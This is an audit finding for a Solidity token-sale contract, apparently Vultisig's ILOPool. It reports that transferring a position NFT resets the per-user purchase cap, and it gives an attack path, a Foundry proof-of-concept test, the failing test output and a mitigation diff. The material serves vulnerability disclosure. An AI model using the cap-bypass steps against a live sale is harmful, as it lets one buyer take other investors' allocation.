# M-2: Transferring the position NFT resets `maxCapPerUser`

## Severity

Medium

## Contract

`src/ILOPool.sol` — `buy()` (L143-L152)

## Description

`maxCapPerUser` is enforced against the **position** (the NFT), not the buyer:

```solidity
// ILOPool.sol#L143-L152
if (balanceOf(recipient) == 0) {
    _mint(recipient, (tokenId = _nextId++));
    _positionVests[tokenId].schedule = _vestingConfigs[0].schedule;
} else {
    tokenId = tokenOfOwnerByIndex(recipient, 0);
}

Position storage _position = _positions[tokenId];
require(raiseAmount <= saleInfo.maxCapPerUser - _position.raiseAmount, "UC");
_position.raiseAmount += raiseAmount;
```

If the buyer transfers their NFT away, `balanceOf(recipient)` becomes `0`. The next `buy()` takes the mint branch, creating a fresh position whose `raiseAmount` starts at `0`, so the full per-user cap is available again. The check never looks at how much that address has already bought across its other positions.

## Root Cause

`buy()` uses `balanceOf(recipient) == 0` as a proxy for "first purchase". That is false after an NFT transfer: a repeat buyer can have zero balance while having already used the cap on a position they no longer hold.

## Attack Path

1. Pool configured with `maxCapPerUser = 60000` raise tokens.
2. Investor buys `40000` → NFT #1 with `raiseAmount = 40000`.
3. Investor transfers NFT #1 to another address.
4. Investor buys `40000` again → `balanceOf == 0`, so NFT #2 is minted with `raiseAmount = 0`; the check passes.
5. Investor has now bought `80000` against the `60000` cap.

## Impact

The per-user allocation cap can be bypassed indefinitely by transferring position NFTs between addresses. An attacker can accumulate an arbitrary multiple of `maxCapPerUser` using a single funded address, distorting the sale and taking more than their allowed share of the launch.

## Proof of Concept

### Test file: `test/ILOPool.PoC_M2_NftTransferCapBypass.t.sol`

```solidity
// SPDX-License-Identifier: MIT
pragma solidity =0.7.6;
pragma abicoder v2;

import "./IntegrationTestBase.PoC.sol";
import "../src/interfaces/IILOPool.sol";
import "../src/interfaces/IILOWhitelist.sol";

/// @notice M-2: transferring the position NFT resets maxCapPerUser for the buyer.
/// @dev maxCapPerUser is stored on the position (tokenId), and buy() mints a new position
///      whenever balanceOf(recipient) == 0. Transferring the NFT away makes that condition true,
///      so the buyer can buy the full cap again against a fresh raiseAmount of zero.
contract ILOPoolPoC_M2_NftTransferCapBypass is IntegrationTestBasePoC {
    address iloPool;

    function setUp() external {
        _setupBase();
        iloPool = _initPool(PROJECT_OWNER, _getInitPoolParams());
    }

    function _prepareInvestorAndRecipient() internal {
        vm.prank(PROJECT_OWNER);
        address[] memory accounts = new address[](2);
        accounts[0] = INVESTOR;
        accounts[1] = INVESTOR_2;
        IILOWhitelist(iloPool).batchWhitelist(accounts);

        vm.prank(INVESTOR);
        IERC20(USDC).approve(iloPool, 1000000000 ether);
        _writeTokenBalance(USDC, INVESTOR, 1000000000 ether);
    }

    function test_M2_NftTransferResetsMaxCapPerUser() external {
        _prepareInvestorAndRecipient();

        // First buy: 40000 of the 60000 per-user cap.
        vm.warp(SALE_START + 1);
        vm.prank(INVESTOR);
        (uint256 firstId,) = IILOPool(iloPool).buy(40000 ether, INVESTOR);

        // Second buy without transferring must revert (40000 + 40000 > 60000).
        vm.warp(SALE_START + 2);
        vm.prank(INVESTOR);
        vm.expectRevert(bytes("UC"));
        IILOPool(iloPool).buy(40000 ether, INVESTOR);

        // Transfer the position NFT away. The buyer now holds no position.
        vm.prank(INVESTOR);
        IILOPool(iloPool).transferFrom(INVESTOR, INVESTOR_2, firstId);
        assertEq(IILOPool(iloPool).balanceOf(INVESTOR), 0, "investor should hold no position");

        // Buy again. balanceOf(recipient) == 0, so a fresh NFT with raiseAmount 0 is minted.
        vm.warp(SALE_START + 3);
        vm.prank(INVESTOR);
        (uint256 secondId,) = IILOPool(iloPool).buy(40000 ether, INVESTOR);

        (, uint256 firstRaise,,) = IILOPool(iloPool).positions(firstId);
        (, uint256 secondRaise,,) = IILOPool(iloPool).positions(secondId);
        uint256 totalRaisedByInvestor = firstRaise + secondRaise;

        // The cap is meant to limit the buyer across all of their positions.
        assertEq(
            totalRaisedByInvestor,
            40000 ether,
            "BUG: transferring the NFT reset maxCapPerUser; investor raised 80000 against a 60000 cap"
        );
    }
}
```

`IntegrationTestBase.PoC.sol` is a copy of the repo's `IntegrationTestBase.sol` with the dead Ankr fork URL replaced by a working public endpoint; the original is unchanged.

### Expected test result

The PoC fails on the total-bought assertion. The second buy without a transfer is asserted to revert with `UC` and does, so the failure is isolated to the transfer resetting the cap.

```
[FAIL: BUG: transferring the NFT reset maxCapPerUser; investor raised 80000 against a 60000 cap:
  80000000000000000000000 != 40000000000000000000000] test_M2_NftTransferResetsMaxCapPerUser()
```

## Recommended Mitigation

Track the buyer's cumulative raise in a mapping keyed by address, not by position, and check that in `buy()`:

```diff
+ mapping(address => uint256) private _raiseAmountByBuyer;
...
- if (balanceOf(recipient) == 0) {
+ if (balanceOf(recipient) == 0) {
      _mint(recipient, (tokenId = _nextId++));
      _positionVests[tokenId].schedule = _vestingConfigs[0].schedule;
  } else {
      tokenId = tokenOfOwnerByIndex(recipient, 0);
  }

  Position storage _position = _positions[tokenId];
- require(raiseAmount <= saleInfo.maxCapPerUser - _position.raiseAmount, "UC");
+ require(raiseAmount <= saleInfo.maxCapPerUser - _raiseAmountByBuyer[recipient], "UC");
+ _raiseAmountByBuyer[recipient] += raiseAmount;
  _position.raiseAmount += raiseAmount;
```

## How to Run

```bash
cd codebases/2024-06-vultisig
forge test --match-contract ILOPoolPoC_M2_NftTransferCapBypass -vv
```
